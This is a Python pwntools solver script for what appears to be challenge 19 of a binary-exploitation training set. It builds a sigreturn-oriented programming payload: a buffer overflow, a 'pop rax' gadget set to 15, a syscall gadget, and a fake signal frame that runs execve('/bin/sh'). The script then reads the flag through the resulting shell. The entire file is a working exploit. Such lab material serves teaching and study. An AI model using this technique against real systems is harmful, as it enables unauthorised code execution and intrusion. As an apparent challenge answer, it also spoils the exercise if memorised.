"""19 SROP: pop rax = 15 (rt_sigreturn), syscall, and a fake signal frame that sets rax=59 (execve),
rdi="/bin/sh", rsi=rdx=0, rip=syscall."""
from common import chall, start, step, show, done, find_flag, protections, buffer_offset
from pwn import p64, ROP, SigreturnFrame, constants

elf, path, _ = chall("19")
show("protections", protections(elf))
off = buffer_offset(path)
pop_rax = ROP(elf).find_gadget(["pop rax", "ret"])[0]
syscall = next(elf.search(b"\x0f\x05\xc3"))        # syscall; ret
binsh = next(elf.search(b"/bin/sh\x00"))
show("pop rax; ret / syscall; ret / '/bin/sh'", f"{hex(pop_rax)} / {hex(syscall)} / {hex(binsh)}")
frame = SigreturnFrame()
frame.rax, frame.rdi, frame.rsi, frame.rdx, frame.rip = constants.SYS_execve, binsh, 0, 0, syscall
step(f"Payload: {off} bytes padding + pop rax + 15 + syscall + frame ({len(bytes(frame))} bytes)")
_, io = start("19")
io.sendafter(b"something:\n", b"A" * off + p64(pop_rax) + p64(15) + p64(syscall) + bytes(frame))
io.sendline(b"cat flag.txt; exit")
out = io.recvall(timeout=3)
show("shell output", out)
done(find_flag(out))
